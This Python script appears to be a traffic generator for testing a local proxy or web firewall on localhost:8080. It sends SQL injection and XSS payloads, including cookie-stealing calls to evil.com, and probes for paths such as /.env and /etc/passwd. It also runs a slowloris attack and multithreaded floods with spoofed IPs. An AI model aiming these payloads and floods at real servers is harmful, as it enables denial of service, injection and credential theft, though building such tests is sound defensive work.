import time
import socket
import threading
import random
import requests

PROXY = {"http": "http://localhost:8080"}
TARGET = "http://localhost:8080/"

SQLI_PAYLOADS = [
    "/?id=' OR 1=1--",
    "/?q=UNION SELECT * FROM users",
    "/?name='; DROP TABLE users--",
    "/?search=' OR 'a'='a",
    "/?id=1 UNION SELECT null,null--",
    "/?cat=1' AND 1=1--",
    "/?page=1; DROP TABLE sessions--",
    "/?user=admin'--",
    "/?id=1 OR 1=1 xp_cmdshell",
    "/?q=' UNION SELECT username,password FROM admin--",
]

XSS_PAYLOADS = [
    "/?q=<script>alert(1)</script>",
    "/?name=<img src=x onerror=alert(1)>",
    "/?search=javascript:alert(document.cookie)",
    "/?msg=<svg onload=fetch('//evil.com/?c='+document.cookie)>",
    "/?input=<body onload=alert(1)>",
    "/?q=<iframe src=javascript:alert(1)>",
    "/?x=<details open ontoggle=alert(1)>",
    "/?v=<script src=//evil.com/x.js></script>",
    "/?data=<img src=1 onerror=eval(atob('YWxlcnQoMSk='))>",
    "/?f=javascript:/*--></title></style></textarea></script><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
]

CRAWL_PATHS = [
    "/admin", "/wp-login.php", "/.env", "/.git/config",
    "/config.php", "/backup.zip", "/etc/passwd", "/phpmyadmin",
    "/wp-admin", "/server-status", "/.htaccess", "/web.config",
    "/api/users", "/api/admin", "/debug", "/console",
    "/actuator/env", "/actuator/health", "/.DS_Store",
    "/robots.txt", "/sitemap.xml", "/crossdomain.xml",
    "/phpinfo.php", "/info.php", "/test.php", "/shell.php",
    "/upload.php", "/login", "/manager/html", "/jmx-console",
    "/.svn/entries", "/CVS/Root"
]

BOT_AGENTS = [
    "sqlmap/1.7.8#stable (https://sqlmap.org)",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "curl/7.68.0",
    "python-requests/2.28.0",
    "Nikto/2.1.6",
    "masscan/1.3.2",
    "ZmEu",
    "WPScan v3.8.22",
    "dirbuster/1.0-RC1",
    "Acunetix-Aspect-Security",
    "Go-http-client/1.1",
    "libwww-perl/6.52",
    "nuclei/2.9.4",
    "Nmap Scripting Engine",
    "zgrab/0.x",
]

FAKE_IPS = [
    "45.33.32.156", "198.20.99.130", "89.248.167.131", "5.188.206.26",
    "91.240.118.172", "194.165.16.11", "64.227.163.47", "167.94.138.56",
    "185.220.101.42", "80.82.77.33", "209.141.36.24", "198.199.64.217",
    "103.214.119.234", "185.156.177.19", "77.247.181.163", "193.32.162.44",
]

_nukeStop = threading.Event()
_siegeStop = threading.Event()

def burst():
    for i in range(100):
        try:
            requests.get(TARGET, proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.02)  # 50 req/s roughly


def sqli():
    for i in range(20):
        payload = SQLI_PAYLOADS[i % len(SQLI_PAYLOADS)]
        try:
            requests.get("http://localhost:8080" + payload, proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.1)


def xss():
    for i in range(20):
        payload = XSS_PAYLOADS[i % len(XSS_PAYLOADS)]
        try:
            requests.get("http://localhost:8080" + payload, proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.1)


def crawl():
    for path in CRAWL_PATHS:
        try:
            requests.get("http://localhost:8080" + path, proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.15)


def headers():
    hdrs = {"X-Junk-" + str(i): "value" for i in range(25)}
    hdrs["User-Agent"] = "A" * 500
    for i in range(10):
        try:
            requests.get(TARGET, headers=hdrs, proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.2)


def useragent():
    for i in range(30):
        ua = random.choice(BOT_AGENTS)
        path = random.choice(CRAWL_PATHS)
        try:
            requests.get("http://localhost:8080" + path,
                         headers={"User-Agent": ua},
                         proxies=PROXY, timeout=3)
        except:
            pass
        time.sleep(0.1)


def slowloris():
    conns = []
    for i in range(20):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect(("localhost", 8080))
            s.send(b"GET / HTTP/1.1\r\nHost: localhost\r\nX-Init: true\r\n")
            conns.append(s)
        except Exception as e:
            print(f"slowloris connect: {e}")

    for _ in range(6):
        time.sleep(5)
        for s in conns:
            try:
                s.send(b"X")
            except:
                pass

    for s in conns:
        try:
            s.close()
        except:
            pass


def _nukeWorker():
    attack_fns = [_nukeBlast, _nukeSqli, _nukeXss, _nukeCrawl, _nukeHeaders]
    while not _nukeStop.is_set():
        fn = random.choice(attack_fns)
        try:
            fn()
        except:
            pass


def _nukeBlast():
    ip = random.choice(FAKE_IPS)
    hdrs = {
        "X-Forwarded-For": ip,
        "X-Real-IP": ip,
        "User-Agent": random.choice(BOT_AGENTS),
    }
    for _ in range(20):
        if _nukeStop.is_set():
            return
        try:
            requests.get(TARGET, headers=hdrs, proxies=PROXY, timeout=2)
        except:
            pass


def _nukeSqli():
    ip = random.choice(FAKE_IPS)
    hdrs = {"X-Forwarded-For": ip, "X-Real-IP": ip, "User-Agent": random.choice(BOT_AGENTS)}
    payload = random.choice(SQLI_PAYLOADS)
    try:
        requests.get("http://localhost:8080" + payload, headers=hdrs, proxies=PROXY, timeout=2)
    except:
        pass


def _nukeXss():
    ip = random.choice(FAKE_IPS)
    hdrs = {"X-Forwarded-For": ip, "X-Real-IP": ip, "User-Agent": random.choice(BOT_AGENTS)}
    payload = random.choice(XSS_PAYLOADS)
    try:
        requests.get("http://localhost:8080" + payload, headers=hdrs, proxies=PROXY, timeout=2)
    except:
        pass


def _nukeCrawl():
    ip = random.choice(FAKE_IPS)
    hdrs = {
        "X-Forwarded-For": ip,
        "X-Real-IP": ip,
        "User-Agent": random.choice(BOT_AGENTS),
    }
    for path in random.sample(CRAWL_PATHS, min(5, len(CRAWL_PATHS))):
        if _nukeStop.is_set():
            return
        try:
            requests.get("http://localhost:8080" + path, headers=hdrs, proxies=PROXY, timeout=2)
        except:
            pass


def _nukeHeaders():
    ip = random.choice(FAKE_IPS)
    hdrs = {"X-Junk-" + str(i): "x" for i in range(25)}
    hdrs["User-Agent"] = random.choice(BOT_AGENTS) * 3  # oversized UA
    hdrs["X-Forwarded-For"] = ", ".join(random.sample(FAKE_IPS, 4))  # XFF spoofing
    hdrs["X-Real-IP"] = ip
    try:
        requests.get(TARGET, headers=hdrs, proxies=PROXY, timeout=2)
    except:
        pass


def nuke():
    _nukeStop.clear()
    threads = []
    for _ in range(50):
        t = threading.Thread(target=_nukeWorker, daemon=True)
        t.start()
        threads.append(t)

    time.sleep(30)
    _nukeStop.set()
    print("[nuke] stopped after 30s")


def _siegeWorker():
    attack_fns = [_nukeBlast, _nukeSqli, _nukeXss, _nukeCrawl, _nukeHeaders]
    while not _siegeStop.is_set():
        ip = random.choice(FAKE_IPS)
        hdrs = {
            "X-Forwarded-For": ", ".join(random.sample(FAKE_IPS, 4)),
            "X-Real-IP": ip,
            "User-Agent": random.choice(BOT_AGENTS) * random.randint(1, 4),
            "X-Junk-" + str(random.randint(0, 50)): "x" * random.randint(10, 200),
        }
        for fn in random.sample(attack_fns, 3):
            if _siegeStop.is_set():
                return
            try:
                fn()
            except:
                pass


def _siegeSlowloris():
    conns = []
    for _ in range(50):
        if _siegeStop.is_set():
            break
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect(("localhost", 8080))
            s.send(b"GET / HTTP/1.1\r\nHost: localhost\r\nX-Init: siege\r\n")
            conns.append(s)
        except:
            pass

    while not _siegeStop.is_set():
        for s in conns:
            try:
                s.send(b"X")
            except:
                pass
        time.sleep(1)

    for s in conns:
        try:
            s.close()
        except:
            pass


def siege():
    _siegeStop.clear()
    threads = []

    for _ in range(500):
        t = threading.Thread(target=_siegeWorker, daemon=True)
        t.start()
        threads.append(t)

    for _ in range(10):
        t = threading.Thread(target=_siegeSlowloris, daemon=True)
        t.start()
        threads.append(t)

    time.sleep(60)
    _siegeStop.set()
    print("[siege] stopped after 60s")
